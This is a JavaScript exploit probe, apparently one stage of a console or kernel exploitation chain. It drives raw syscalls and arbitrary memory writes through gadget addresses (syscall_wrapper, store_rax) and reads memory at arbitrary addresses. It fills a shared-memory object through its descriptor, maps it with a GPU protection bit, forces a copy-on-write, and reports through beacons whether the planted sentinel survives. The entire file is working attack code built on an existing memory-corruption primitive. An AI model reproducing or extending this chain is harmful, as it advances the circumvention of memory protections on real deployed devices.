// p921 -- fill the shm through its DESCRIPTOR before mapping, then COW: does the page survive where a CPU store killed it? (bench hex0x42424242, 2026-12-18)
//
// WHY: sections 2n and 2o closed the GPU path with "the first CPU write to a GPU-bit page kills the
// process" (31/31 MAP_PRIVATE, 22/22 MAP_SHARED). MotoSquid's 14.00 chain (DEBUG_SETTINGS_14.00.md,
// payload.probe722.js lines 476-486) fills the victim BEFORE mapping it, with write(shmFd, pat, sz),
// and never touches it with a CPU store. We never tested that order: every probe of ours stored
// AFTER the mmap. The p918 capture already shows a GPU-bit page displaying bytes written by another
// path (16/16). This probe is that order, faithful, one page:
//
//   r0  mmap scratch; r1 paint "/dev/gc"; r2 readback, open; r3 shm_open; r4 ftruncate(0x4000)
//   r5  write(shmFd, scratch, 0x4000): the fill through the descriptor. The scratch page is anon
//       RW with the sentinel at +0x1000, so the write copies 0x4000 bytes of user memory.
//   r6  mmap(0, 0x4000, PROT_R|PROT_GPU_R, MAP_PRIVATE, shmFd, 0)  -> P   [beacon first]
//   r7  mlock(P, 0x4000)
//   r8  read P+0x1000 with read_memory: is the descriptor fill visible through the mapping?
//   r9  announce; mprotect(P, 0x4000, PROT_R|PROT_W|PROT_GPU_R)   the COW split. THE STEP THAT
//       MATTERS: does a pre-filled page survive the COW copy where a CPU-store page killed?
//   r10 read P+0x1000 again: the sentinel surviving the COW means the copy carried the fill.
//   r11 summary
//
// READING:
//   r8 read == SENT            DESCRIPTOR_FILL_VISIBLE
//   r9 mprotect == 0, r10 == SENT   PRE_FILLED_PAGE_SURVIVES_COW     (2n/2o's closure is about
//                                                                    CPU stores, not the page)
//   r9 mprotect == 0, r10 != SENT   COW_DROPS_FILL
//   process ends at r9              the COW on a pre-filled page is lethal too
// errno read only after a -1. Re-assignable globals.
function gx_run() {
  const T = native_context.targets;
  const r = globalThis.POC_ROUND || 0;
  if (r === 0) globalThis.POC_ROUNDS = 12;

  if (!globalThis.GX) {
    globalThis.GX = {
      MMAP: 477, OPEN: 5, WRITE: 4, MLOCK: 203, FTRUNCATE: 480, SHM_OPEN: 482, MPROTECT: 74,
      PROT_R: 1, PROT_W: 2, PROT_GPU_R: 0x10, MAP_PRIVATE: 2, MAP_ANON: 0x1000, O_RDWR: 2,
      page: 0, P: 'na', done: false,
      gcfd: 'na', e_gc: 'na', shmfd: 'na', e_shm: 'na', ftr: 'na', e_ftr: 'na',
      wr: 'na', e_wr: 'na', e_P: 'na', lock: 'na', e_lock: 'na', got0: null, prot: 'na', e_prot: 'na', got1: null,
    };
    const K = globalThis.GX;
    K.PATH = '/dev/gc';
    K.SENT = 0x5151515151515151n;         // "QQQQQQQQ": the descriptor fill's marker
  }
  const K = globalThis.GX;
  const P = globalThis.POC_PREV || [];
  const s64 = v => (v === undefined || v === null) ? 'na' : Number(BigInt.asIntN(64, typeof v === 'bigint' ? v : BigInt(v)));
  const getpid = () => [{ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] }];
  const call = (address, args) => ({ address: address, args: args });
  const sc = (id, args) => ({ rax: id, address: T.syscall_wrapper, args: args });
  const store = (val, addr) => ({ rax: val, address: T.store_rax, args: [addr] });
  const errnoAt = (ptr) => {
    if (typeof ptr !== 'bigint' || ptr === 0n) return 'no_pointer';
    try {
      const b = read_memory(Number(ptr), 4, 'ERRNO_GX');
      return String((b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)) >>> 0);
    } catch (e) { return 'read_failed'; }
  };
  const readQ = (addr, label) => {
    const b = read_memory(Number(addr), 8, label);
    let q = 0n;
    for (let i = 7; i >= 0; i--) q = (q << 8n) | BigInt(b[i]);
    return q;
  };
  const code = (ret, e) => (ret === -1) ? e : (ret === 'na' ? 'na' : '0');
  const hx = v => (v === 'na' || v === undefined || v === null) ? 'na' : '0x' + (v >>> 0).toString(16);
  const paintPath = () => {
    const bytes = [];
    for (let i = 0; i < K.PATH.length; i++) bytes.push(K.PATH.charCodeAt(i));
    bytes.push(0);
    while (bytes.length % 8) bytes.push(0);
    const out = [];
    for (let i = 0; i < bytes.length; i += 8) {
      let q = 0n;
      for (let j = 7; j >= 0; j--) q = (q << 8n) | BigInt(bytes[i + j]);
      out.push(store(q, K.page + i));
    }
    return out;
  };
  const finish = (verdict, extra) => {
    beacon('GX_SUM', 'gcfd=' + K.gcfd + '|shmfd=' + K.shmfd + '|ftruncate=' + K.ftr +
      '|write=' + K.wr + '|errno_write=' + code(K.wr, K.e_wr) +
      '|P=' + hx(K.P) + '|mlock=' + K.lock +
      '|read_before_COW=' + (K.got0 === null ? 'none' : '0x' + K.got0.toString(16)) +
      '|mprotect=' + K.prot + '|errno_mprotect=' + code(K.prot, K.e_prot) +
      '|read_after_COW=' + (K.got1 === null ? 'not_reached' : '0x' + K.got1.toString(16)) +
      '|verdict=' + verdict + '|done=1' + (extra ? '|' + extra : ''));
    flush_beacons();
    K.done = true;
  };

  let plan;
  if (r === 0) {
    plan = [sc(K.MMAP, [0, 0x4000, 3, K.MAP_ANON, 0xffffffff, 0])];
  } else if (r === 1) {
    K.page = s64(P[1]);
    beacon('GX_SETUP', 'page=' + hx(K.page) + '|done=1');
    flush_beacons();
    if (!(Number.isSafeInteger(K.page) && K.page > 0x10000)) { finish('scratch_mmap_refused'); plan = getpid(); }
    else {
      // the path goes at +0; the fill's sentinel at +0x1000 of the same page
      plan = paintPath().concat([store(K.SENT, K.page + 0x1000), getpid()[0]]);
      beacon('GX_CALL', 'op=paint|path_and_sentinel');
      flush_beacons();
    }
  } else if (r === 2) {
    if (K.done) { plan = getpid(); }
    else {
      const q = readQ(K.page, 'GX_PATH'), s = readQ(K.page + 0x1000, 'GX_SENT');
      const ok = (q === 0x0063672f7665642fn && s === K.SENT);
      beacon('GX_WRITE', 'readback=' + (ok ? 'ok' : 'mismatch') + '|done=1');
      flush_beacons();
      if (!ok) { finish('PATH_PAINT_FAILED'); plan = getpid(); }
      else {
        beacon('GX_CALL', 'op=open|path=page|flags=O_RDWR');
        flush_beacons();
        plan = [sc(K.OPEN, [K.page, K.O_RDWR, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 3) {
    if (K.done) { plan = getpid(); }
    else {
      K.gcfd = s64(P[1]); K.e_gc = errnoAt(P[2]);
      beacon('GX_R1', 'open_gc=' + K.gcfd + '|errno=' + code(K.gcfd, K.e_gc) + '|done=1');
      flush_beacons();
      if (!(K.gcfd > 2 && K.gcfd < 64)) { finish('GC_OPEN_REFUSED'); plan = getpid(); }
      else {
        beacon('GX_CALL', 'op=shm_open|path=SHM_ANON|flags=O_RDWR');
        flush_beacons();
        plan = [sc(K.SHM_OPEN, [1, K.O_RDWR, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 4) {
    if (K.done) { plan = getpid(); }
    else {
      K.shmfd = s64(P[1]); K.e_shm = errnoAt(P[2]);
      beacon('GX_R2', 'shm_open=' + K.shmfd + '|errno=' + code(K.shmfd, K.e_shm) + '|done=1');
      flush_beacons();
      if (!(K.shmfd > 2 && K.shmfd < 64)) { finish('SHM_OPEN_REFUSED'); plan = getpid(); }
      else {
        beacon('GX_CALL', 'op=ftruncate|fd=' + K.shmfd + '|len=0x4000');
        flush_beacons();
        plan = [sc(K.FTRUNCATE, [K.shmfd, 0x4000]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 5) {
    if (K.done) { plan = getpid(); }
    else {
      K.ftr = s64(P[1]); K.e_ftr = errnoAt(P[2]);
      beacon('GX_R3', 'ftruncate=' + K.ftr + '|errno=' + code(K.ftr, K.e_ftr) + '|done=1');
      flush_beacons();
      if (K.ftr === -1) { finish('FTRUNCATE_REFUSED'); plan = getpid(); }
      else {
        // THE DIFFERENCE: fill through the descriptor, BEFORE any mapping exists
        beacon('GX_CALL', 'op=write_shm|fd=' + K.shmfd + '|src=scratch|len=0x4000|via=descriptor_before_mmap');
        flush_beacons();
        plan = [sc(K.WRITE, [K.shmfd, K.page, 0x4000]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 6) {
    if (K.done) { plan = getpid(); }
    else {
      K.wr = s64(P[1]); K.e_wr = errnoAt(P[2]);
      beacon('GX_R4', 'write=' + K.wr + '|errno=' + code(K.wr, K.e_wr) + '|done=1');
      flush_beacons();
      if (K.wr !== 0x4000) { finish('WRITE_REFUSED'); plan = getpid(); }
      else {
        beacon('GX_CALL', 'op=mmap_priv|fd=' + K.shmfd + '|prot=0x11|MAP_PRIVATE|len=0x4000|warn=prot_0x10_on_shm');
        flush_beacons();
        plan = [sc(K.MMAP, [0, 0x4000, K.PROT_R | K.PROT_GPU_R, K.MAP_PRIVATE, K.shmfd, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 7) {
    if (K.done) { plan = getpid(); }
    else {
      K.P = s64(P[1]); K.e_P = errnoAt(P[2]);
      beacon('GX_R5', 'P=' + hx(K.P) + '|errno=' + code(K.P, K.e_P) + '|done=1');
      flush_beacons();
      if (K.P === -1) { finish('SHM_GPU_BIT_REFUSED'); plan = getpid(); }
      else { plan = [sc(K.MLOCK, [K.P, 0x4000]), call(T.errno_fn, [])]; }
    }
  } else if (r === 8) {
    if (K.done) { plan = getpid(); }
    else {
      K.lock = s64(P[1]); K.e_lock = errnoAt(P[2]);
      beacon('GX_R6', 'mlock=' + K.lock + '|errno=' + code(K.lock, K.e_lock) + '|done=1');
      flush_beacons();
      if (K.lock === -1) { finish('MLOCK_REFUSED'); plan = getpid(); }
      else {
        // a READ, not a store: p917 measured that a read of this page returns (3/3).
        // announced first: if the read is lethal, this line is the last record and names the step
        beacon('GX_CALL', 'op=read_pre|addr=' + hx(K.P + 0x1000) + '|warn=first_cpu_read_of_pre_filled_gpu_page');
        flush_beacons();
        K.got0 = readQ(K.P + 0x1000, 'GX_PRE');
        beacon('GX_R7', 'read_before_COW=0x' + K.got0.toString(16) + '|fill_visible=' + (K.got0 === K.SENT ? 1 : 0) + '|done=1');
        flush_beacons();
        plan = getpid();
      }
    }
  } else if (r === 9) {
    if (K.done) { plan = getpid(); }
    else {
      // THE STEP THAT MATTERS: the COW split on a page filled before it was mapped.
      beacon('GX_CALL', 'op=mprotect_cow|addr=' + hx(K.P) + '|prot=0x13|len=0x4000|warn=cow_on_pre_filled_page');
      flush_beacons();
      plan = [sc(K.MPROTECT, [K.P, 0x4000, K.PROT_R | K.PROT_W | K.PROT_GPU_R]), call(T.errno_fn, [])];
    }
  } else if (r === 10) {
    if (K.done) { plan = getpid(); }
    else {
      K.prot = s64(P[1]); K.e_prot = errnoAt(P[2]);
      beacon('GX_R8', 'mprotect=' + K.prot + '|errno=' + code(K.prot, K.e_prot) + '|done=1');
      flush_beacons();
      if (K.prot === -1) { finish('COW_REFUSED'); plan = getpid(); }
      else {
        K.got1 = readQ(K.P + 0x1000, 'GX_POST');
        const kept = (K.got1 === K.SENT);
        beacon('GX_R9', 'read_after_COW=0x' + K.got1.toString(16) + '|fill_kept=' + (kept ? 1 : 0) + '|done=1');
        flush_beacons();
        finish(kept ? 'PRE_FILLED_PAGE_SURVIVES_COW' : 'COW_DROPS_FILL');
        plan = getpid();
      }
    }
  } else {
    plan = getpid();
  }

  globalThis.POC_TAGS = ['call0', 'call1', 'call2'];
  return plan;
}

function gx_done() {
  return (globalThis.POC_ROUND || 0) >= 10 || (globalThis.GX && globalThis.GX.done === true);
}

var poc_run = gx_run;
var poc_done = gx_done;
